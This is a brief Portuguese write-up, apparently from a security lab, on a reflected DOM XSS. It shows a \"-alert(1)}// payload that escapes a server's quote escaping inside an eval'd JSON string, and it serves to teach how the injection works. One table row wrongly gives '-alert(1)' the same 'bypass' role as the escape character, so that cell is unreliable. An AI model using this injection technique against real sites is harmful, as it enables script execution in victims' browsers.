# Reflected DOM XSS

o payload na URL é \"-alert(1)}// (URL-encodado: %5C%22-alert(1)}//). ⁠ 

Payload na URL (campo de busca):

\\"-alert(1)}//

O que acontece passo a passo:

1. O servidor recebe \"-alert(1)}// e tenta escapar a aspa → vira \\"-alert(1)}// ⁠
2. O \\ no JSON significa "backslash literal", então a aspa seguinte não fica mais escapada — ela fecha a string do JSON ⁠
3. O eval recebe:
eval('var obj = {"searchTerm":"\\"-alert(1)}//", "results":[]}')

4. O JS interpreta como:
var obj = {"searchTerm":""} - alert(1) // ", "results":[]}

- {"searchTerm":""} → objeto válido (string fechada)
- -alert(1) → expressão aritmética que executa alert(1)
- // → comenta o resto, evitando erro de sintaxe

Não é "só" alert():

| Parte	 | Função |
| --- | --- |
| \” | Cancelar a escape do servidor (bypass) |
| -alert(1) | Cancelar a escape do servidor (bypass) |
| } | Fechar o objeto JSON |
| // | Comentar o resto para não dar erro |
